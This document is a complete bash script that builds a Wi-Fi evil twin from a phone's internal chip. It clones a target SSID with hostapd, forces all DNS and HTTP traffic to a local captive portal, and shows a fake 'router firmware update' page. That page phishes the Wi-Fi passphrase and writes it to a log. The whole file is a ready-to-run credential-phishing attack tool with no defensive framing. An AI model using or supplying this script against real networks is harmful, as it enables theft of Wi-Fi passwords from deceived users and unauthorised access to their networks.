#!/bin/bash
# Internal-chip rogue AP / evil twin (no external adapter). Clones an open AP with the
# given SSID on wlan0, hands out DHCP, and redirects all HTTP to a captive portal that
# phishes the Wi-Fi password. Works against WPA2 and WPA3 targets because it steals the
# passphrase from the user, not the crypto. Run inside the Kali chroot as root.
#   eviltwin <SSID> [channel]
# Stop with Ctrl-C; it tears everything down.
set -uo pipefail
SSID="${1:?usage: eviltwin <SSID> [channel]}"
CH="${2:-6}"
IF=wlan0
GW=10.0.0.1
WORK=/tmp/eviltwin
mkdir -p "$WORK"

cleanup(){
  kill "${HAPID:-0}" "${DNPID:-0}" "${WEBPID:-0}" 2>/dev/null || true
  iptables -t nat -F 2>/dev/null || true
  ip addr flush dev "$IF" 2>/dev/null || true
  echo "[*] stopped"; exit 0
}
trap cleanup INT TERM

# Internal qcacld can't be station + AP at once: take wifi into AP use.
nmcli radio wifi off 2>/dev/null || true
rfkill unblock wifi 2>/dev/null || true
ip link set "$IF" down; ip addr flush dev "$IF"; ip link set "$IF" up
ip addr add "$GW/24" dev "$IF"

cat > "$WORK/hostapd.conf" <<EOF
interface=$IF
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CH
auth_algs=1
wmm_enabled=0
EOF

cat > "$WORK/dnsmasq.conf" <<EOF
interface=$IF
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.100,255.255.255.0,12h
dhcp-option=3,$GW
dhcp-option=6,$GW
address=/#/$GW
EOF

# Captive portal: any page -> password prompt; POST logs the entry.
mkdir -p "$WORK/www"
cat > "$WORK/www/index.php" <<'EOF'
<?php if(!empty($_POST['pwd'])){ file_put_contents('/tmp/eviltwin/creds.log', date('c')." ".$_POST['pwd']."\n", FILE_APPEND); echo "<h3>Connecting... please wait.</h3>"; exit; } ?>
<!doctype html><meta name=viewport content="width=device-width,initial-scale=1">
<h2>Router firmware update</h2><p>Re-enter your Wi-Fi password to continue.</p>
<form method=post><input name=pwd type=password placeholder="Wi-Fi password" style="font-size:1.2em">
<button>Connect</button></form>
EOF

iptables -t nat -F
iptables -t nat -A PREROUTING -i "$IF" -p tcp --dport 80 -j DNAT --to "$GW:80"

hostapd "$WORK/hostapd.conf" > "$WORK/hostapd.log" 2>&1 & HAPID=$!
sleep 3
if ! kill -0 "$HAPID" 2>/dev/null; then echo "[!] hostapd failed on internal chip:"; tail -5 "$WORK/hostapd.log"; cleanup; fi
dnsmasq -C "$WORK/dnsmasq.conf" -d > "$WORK/dnsmasq.log" 2>&1 & DNPID=$!
( cd "$WORK/www" && php -S "$GW:80" ) > "$WORK/web.log" 2>&1 & WEBPID=$!

echo "[+] evil twin '$SSID' up on $IF ch $CH"
echo "[+] captured passwords -> $WORK/creds.log"
echo "[*] Ctrl-C to stop"
tail -f "$WORK/creds.log" 2>/dev/null &
wait "$HAPID"
